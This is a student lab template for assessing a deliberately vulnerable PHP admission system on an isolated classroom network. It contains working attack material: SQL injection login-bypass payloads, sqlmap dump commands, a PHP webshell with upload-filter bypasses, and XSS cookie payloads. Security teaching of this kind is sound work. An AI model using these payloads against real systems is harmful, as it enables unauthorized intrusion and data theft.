# Week 12 Lab – Online Admission System Vulnerability Assessment

> **How to use this page:** Each `> 🧭 GUIDE` block tells you what to do on the box. Each `<!-- TODO -->` marks something you fill in from **your own** Burp history and screenshots. Delete the guide blocks and TODOs before you submit.

**Target:** `http://192.168.77.90/` (isolated classroom LAN)
**Scope:** `192.168.77.90` only. Don't scan or attack anything else.
**Tester:** <!-- TODO: your name --> | **Date:** <!-- TODO -->
**Tools:** Kali, Firefox, Burp Suite Community, sqlmap, gobuster

---

## Rubric Coverage Map

| Rubric item | Points | Where it's satisfied on this page |
|---|---|---|
| Finding 1 – Vulnerability Exploitation | 15 | [Finding 1 – SQL Injection](#finding-1--sql-injection-admin-auth-bypass--db-dump) |
| Finding 2 – Vulnerability Exploitation | 15 | [Finding 2 – Unrestricted File Upload → RCE](#finding-2--unrestricted-file-upload--remote-code-execution) |
| Finding 3 – Vulnerability Exploitation | 15 | [Finding 3 – Stored XSS](#finding-3--stored-cross-site-scripting) |
| Finding 4 – Vulnerability Exploitation | 15 | [Finding 4 – IDOR](#finding-4--idor-broken-object-level-authorization) |
| *(backup, best 4 scored)* | – | [Finding 5 – Information Disclosure](#finding-5-backup--information-disclosure) |
| Screenshots of each attack | 20 | Every finding has **Entry point → Crafted request → Server response → Result** screenshots |
| Explanation of how each attack was achieved | 20 | Every finding has **Discovery → Payload construction → Root cause → Impact** |

**What each finding needs for full credit (15 pts):**
- [ ] Vulnerable input or feature named (page + parameter)
- [ ] Exact request or payload, copied from Burp
- [ ] Server response (status line, key headers, relevant body)
- [ ] Demonstrated effect (access, data extraction or code execution)
- [ ] Root cause different from the other findings

---

## 1. Setup

> 🧭 **GUIDE:** Set up the same Burp workflow as week 11.
> 1. Firefox → Settings → Network Settings → Manual proxy `127.0.0.1:8080` (also use it for HTTPS).
> 2. Burp → Temporary project → Use Burp defaults → Proxy → Intercept **on**.
> 3. Load `http://192.168.77.90/` and confirm the request shows up in Burp. Then turn Intercept **off** and use **HTTP history** as your evidence log.
> 4. Register **two** applicant accounts: **A** is you, **B** is the victim for IDOR. Only test against your own accounts.

| Item | Value |
|---|---|
| Applicant A | <!-- TODO: id --> |
| Applicant B (victim) | <!-- TODO: id --> |
| Stack fingerprint | <!-- TODO: Server / X-Powered-By headers, cookie name --> |

**Screenshot 0 – Burp intercepting the target:**
`![S0 Burp intercept](images/s0-burp-intercept.png)`

---

## 2. Application Map

> 🧭 **GUIDE:** Click through every page three times: anonymous, as applicant A, then as admin (after Finding 1). Fill this table in from **Burp → Target → Site map**. Expected pages from the reference: `index.php`, `adminlogin.php`, `documents.php`, `viewform.php`, `viewdoc.php`, `admin.php`, `adminac.php`, `/studentproof/`. Confirm each one and add anything the instructor added.

| Endpoint | Method | Who can reach it | What it does | Parameters |
|---|---|---|---|---|
| `/index.php` | GET/POST | anyone | applicant login | <!-- TODO --> |
| `<registration page>` | POST | anyone | register an applicant | <!-- TODO --> |
| `/adminlogin.php` | POST | anyone | admin login | <!-- TODO --> |
| `/documents.php` | POST | applicant | document upload | <!-- TODO: file field names --> |
| `/viewform.php` | GET | applicant/admin | view an application | <!-- TODO --> |
| `/viewdoc.php` | GET | applicant/admin | view documents | <!-- TODO --> |
| `/admin.php` | GET/POST | admin | dashboard | <!-- TODO --> |
| `/adminac.php` | GET | admin | accept/reject | <!-- TODO --> |
| `/studentproof/` | GET | ? | upload storage | – |

**Screenshot 0b – Burp site map:**
`![S0b site map](images/s0b-sitemap.png)`

---

## 3. Findings Summary

| # | Finding | Vulnerable input | Payload / action | Effect | OWASP 2021 | CWE |
|---|---|---|---|---|---|---|
| 1 | SQL Injection | `adminlogin.php` → <!-- param --> | `' OR '1'='1'#` + sqlmap | admin login with no password, DB dump | A03 | CWE-89 |
| 2 | Unrestricted Upload → RCE | `documents.php` → <!-- field --> | `shell.php` webshell | commands run as <!-- user --> | A04 | CWE-434 |
| 3 | Stored XSS | <!-- page → field --> | `<img src=x onerror=alert(document.domain)>` | JS runs in admin's browser | A03 | CWE-79 |
| 4 | IDOR | `viewform.php` / `viewdoc.php` → `id` | change `id` to B's | A reads B's PII | A01 | CWE-639 |
| 5 | *(backup)* Info Disclosure | `/studentproof/`, errors, leftovers | browse without a login | documents exposed | A05 | CWE-548 / 209 |

**Distinct root causes:** (1) SQL built by string concatenation, (2) no file-type validation plus uploads that can run inside the web root, (3) no output encoding, (4) no ownership check on object access. Findings 1 and 4 use the same `id` parameter, but parameterized queries fix 1 and leave 4 fully exploitable, so they are separate flaws.

---

## Finding 1 – SQL Injection: Admin Auth Bypass + DB Dump

**Where:** `/adminlogin.php` (POST) <!-- param -->, plus `/viewform.php?id=` | **Tools:** Burp, sqlmap | **OWASP:** A03 | **CWE:** CWE-89 | **ATT&CK:** T1190, T1078

### Discovery
> 🧭 **GUIDE:**
> 1. View-source on the admin login page to get the real field names (the reference says `a_id` / `a_ps`).
> 2. Send a normal bad login (`test`), then `test'`. In **Repeater**, compare the two raw responses: an SQL error, a blank page or a different length means the input is injectable.
> 3. Confirm with a boolean pair: `' OR '1'='1'#` (true) vs `' OR '1'='2'#` (false).

<!-- TODO: write 2–4 sentences in your own words on what you saw -->

`![F1-a Entry point – admin login form/view-source](images/f1a-entry.png)`
`![F1-b Probe – single quote error](images/f1b-probe.png)`

### Payload / Request
> 🧭 **GUIDE:** With Intercept on, submit Admin ID `' OR '1'='1'#` and any password. Copy the **raw** request from Burp below.

```http
<!-- TODO: paste exact request from Burp -->
```
`![F1-c Crafted request in Burp](images/f1c-request.png)`

### Server Response
```http
<!-- TODO: status line + Location / Set-Cookie headers -->
```

### Result
<!-- TODO: which admin account you landed in -->
`![F1-d Result – admin dashboard](images/f1d-result.png)`

### Data Extraction (same root cause, second effect)
> 🧭 **GUIDE:** Grab your session cookie from Burp, then:
> ```bash
> sqlmap -u "http://192.168.77.90/viewform.php?id=1" --cookie="PHPSESSID=<yours>" --batch --dbs
> sqlmap -u "..." --cookie="..." --batch -D <db> --tables
> sqlmap -u "..." --cookie="..." --batch -D <db> -T <admin_table> --dump
> # POST form: Burp → right-click request → Copy to file → login.req
> sqlmap -r login.req -p a_id --batch --current-db
> ```
> Also check whether the passwords in the dump are plaintext. Plaintext storage is a bonus weakness (CWE-256).

`![F1-e sqlmap injection point](images/f1e-sqlmap-point.png)`
`![F1-f sqlmap dump](images/f1f-sqlmap-dump.png)`

**Additional instances (same finding, not separate):** <!-- TODO: e.g. admin.php markof, adminac.php id, viewdoc.php id – only ones you confirmed -->

### Root Cause
<!-- TODO: explain in your own words. The input is concatenated into the query, ' closes the string, OR '1'='1' makes the WHERE clause always true, and # comments out the password check -->

### Security Impact
<!-- TODO: admin takeover by anyone on the network, full DB read, systemic across pages -->

### Remediation
Use prepared statements with bound parameters, `password_hash()`/`password_verify()`, generic error messages and a least-privilege DB user.

---

## Finding 2 – Unrestricted File Upload → Remote Code Execution

**Where:** `/documents.php` → <!-- field --> → `/studentproof/` | **Tools:** Burp, browser | **OWASP:** A04 | **CWE:** CWE-434 | **ATT&CK:** T1190, T1505.003

### Discovery
> 🧭 **GUIDE:**
> 1. As applicant A, open Upload Documents and upload a real `.jpg`. Find out where it lands (likely `/studentproof/<name>`) and whether the original filename is kept.
> 2. Try a harmless `.php` file and record what happens: accepted, blocked by extension, or blocked by Content-Type.

<!-- TODO -->
`![F2-a Entry point – upload form](images/f2a-entry.png)`

### Payload / Request
> 🧭 **GUIDE:** Shell file: `<?php echo shell_exec($_GET["cmd"]); ?>`. Upload it with Intercept on. If it's blocked, use **only** the bypass that matches the filter you saw:
>
> | Filter seen | Bypass |
> |---|---|
> | none | upload `shell.php` as-is |
> | Content-Type check | set the part's `Content-Type: image/jpeg` |
> | extension blacklist | `.phtml` / `.php5` / `.pht` / `.PhP` |
> | magic-byte check | prepend `GIF89a;` |

```http
<!-- TODO: paste multipart request, showing filename="..." and Content-Type -->
```
`![F2-b Crafted upload request](images/f2b-request.png)`

**Filter observed / bypass used:** <!-- TODO -->

### Server Response
```http
<!-- TODO -->
```
`![F2-c Upload accepted](images/f2c-response.png)`

### Result
> 🧭 **GUIDE:** Browse to `/studentproof/shell.php?cmd=id`, then `?cmd=ls%20-la`, then use `cat` on the DB connection file you find in the web root.

<!-- TODO: id output, what config file revealed -->
`![F2-d id output](images/f2d-id.png)`
`![F2-e config file read](images/f2e-config.png)`

### Root Cause
<!-- TODO: no content/extension validation, filename kept, stored in web root where Apache executes .php -->

### Security Impact
<!-- TODO: RCE as web user, only a free account needed, DB creds, pivot foothold -->

### Remediation
Allow-list extensions and verify content (`finfo_file`, `getimagesize`), use random server-side filenames, store files outside the web root or disable PHP in the upload directory, and serve files through an ownership-checked script.

---

## Finding 3 – Stored Cross-Site Scripting

**Where:** <!-- form page → field --> rendered on <!-- view page --> | **Tools:** Burp, browser | **OWASP:** A03 | **CWE:** CWE-79 | **ATT&CK:** T1059.007, T1539

### Discovery
> 🧭 **GUIDE:**
> 1. Fill **every** free-text field with a unique canary plus a tag: `<b>xss1</b>`, `<b>xss2</b>`, and so on.
> 2. Open every page that displays the record (your own view, and the admin view using your Finding 1 session). Press Ctrl+U and search for each canary.
> 3. A tag that comes back raw (not `&lt;b&gt;`) marks your sink.
> 4. If nothing stored is unescaped, test reflected parameters the same way. Reflected XSS still counts as this finding.

<!-- TODO -->
`![F3-a Entry point – field with canary](images/f3a-entry.png)`
`![F3-b view-source unescaped canary](images/f3b-probe.png)`

### Payload / Request
> 🧭 **GUIDE:** Use the payload without quotes so it survives the SQL INSERT: `<img src=x onerror=alert(document.domain)>`. Then use `<script>alert(document.cookie)</script>` to show the cookie isn't HttpOnly.

```http
<!-- TODO -->
```
`![F3-c Crafted request](images/f3c-request.png)`

### Server Response
```http
<!-- TODO: snippet of the rendering page with the payload unescaped -->
```

### Result
`![F3-d Alert in admin view](images/f3d-alert.png)`
`![F3-e document.cookie alert](images/f3e-cookie.png)`

### Root Cause
<!-- TODO: stored as-is, echoed without htmlspecialchars() -->

### Security Impact
<!-- TODO: fires for every viewer including the admin, no click needed, cookie theft leads to admin takeover -->

### Remediation
Use `htmlspecialchars($v, ENT_QUOTES, 'UTF-8')` on all output, set HttpOnly/Secure/SameSite cookies, add a CSP header and validate input.

---

## Finding 4 – IDOR (Broken Object-Level Authorization)

**Where:** `/viewform.php?id=`, `/viewdoc.php?id=` | **Tools:** Burp Repeater | **OWASP:** A01 | **CWE:** CWE-639 | **ATT&CK:** T1190

### Discovery
> 🧭 **GUIDE:**
> 1. As A, open View Form and note `id=<A>` in Burp.
> 2. Note B's id and whether the IDs are sequential.
> 3. Send A's request to Repeater, keep **A's cookie**, and change `id` to B's.
> 4. Bonus: send the same URL with **no cookie**. If it still loads, add CWE-862 (missing authentication).

<!-- TODO -->
`![F4-a A's own record, id visible](images/f4a-entry.png)`

### Payload / Request
```http
GET /viewform.php?id=<B> HTTP/1.1
Host: 192.168.77.90
Cookie: PHPSESSID=<A's session>
```
<!-- TODO: paste your real one, plus the viewdoc.php version -->
`![F4-b Repeater with id changed](images/f4b-request.png)`

### Server Response
```http
<!-- TODO: 200 OK + B's data highlighted -->
```

### Result
<!-- TODO: list exactly which of B's fields and documents were exposed -->
`![F4-c B's record in A's session](images/f4c-result.png)`

### Root Cause
<!-- TODO: the page trusts the id from the URL and never checks that the record belongs to the session user. Prepared statements wouldn't fix this, which is why it's distinct from Finding 1 -->

### Security Impact
<!-- TODO: enumerate every applicant's PII and ID documents -->

### Remediation
Scope every query to the session owner (`WHERE id = ? AND student_id = ?`) and give admins a separate role-checked path. UUIDs only slow enumeration down.

---

## Finding 5 (Backup) – Information Disclosure

**Where:** `/studentproof/`, verbose errors, leftover files | **Tools:** browser, gobuster | **OWASP:** A05 | **CWE:** CWE-548, CWE-209, CWE-538

> 🧭 **GUIDE:**
> ```bash
> # in a private window (no session):
> http://192.168.77.90/studentproof/
> http://192.168.77.90/robots.txt
> gobuster dir -u http://192.168.77.90/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,sql,bak,zip
> ```
> Look for "Index of /studentproof", `.sql` dumps and DB config files.

`![F5-a Unauthenticated /studentproof/](images/f5a-entry.png)`
`![F5-b gobuster output](images/f5b-gobuster.png)`
`![F5-c exposed documents](images/f5c-result.png)`

**Root cause / Impact / Fix:** <!-- TODO: Options Indexes on, uploads in the web root, display_errors on → set Options -Indexes, move uploads, delete leftovers, display_errors Off -->

---

## Other Candidates Checked

| Candidate | How tested | Result |
|---|---|---|
| Plaintext passwords | password column in the F1 dump | <!-- TODO --> |
| CSRF | look for tokens on accept/reject and form posts | <!-- TODO --> |
| No lockout | Burp Intruder, 20 bad logins | <!-- TODO --> |
| Missing auth on admin pages | `admin.php` / `adminac.php` with no cookie | <!-- TODO --> |

---

## Submission Checklist

- [ ] 4 findings (+1 backup), each with a **different root cause**
- [ ] Each finding: vulnerable input named, exact request, server response, demonstrated effect
- [ ] Screenshots labeled **F#-letter**, showing entry point → crafted request → result, with Burp tampering visible
- [ ] Each explanation covers discovery, payload construction, root cause and impact, written so someone could reproduce it
- [ ] All `<!-- TODO -->` and `🧭 GUIDE` blocks resolved or removed
- [ ] `images/` uploaded to the wiki repo (`git clone https://github.com/<you>/<repo>.wiki.git`)
- [ ] Scope respected: only `192.168.77.90`, and IDOR only against my own account B

## References
- Base app: projectworlds Online Admission System (modified by the instructor)
- NVD advisories for the base app: CVE-2025-8471 (adminlogin.php), CVE-2025-8496 (viewform.php), CVE-2025-8436 (viewdoc.php), CVE-2025-8338 (adminac.php), CVE-2025-8247 (admin.php), CVE-2024-0783 (documents.php upload)
- OWASP Top 10 2021; MITRE CWE; MITRE ATT&CK
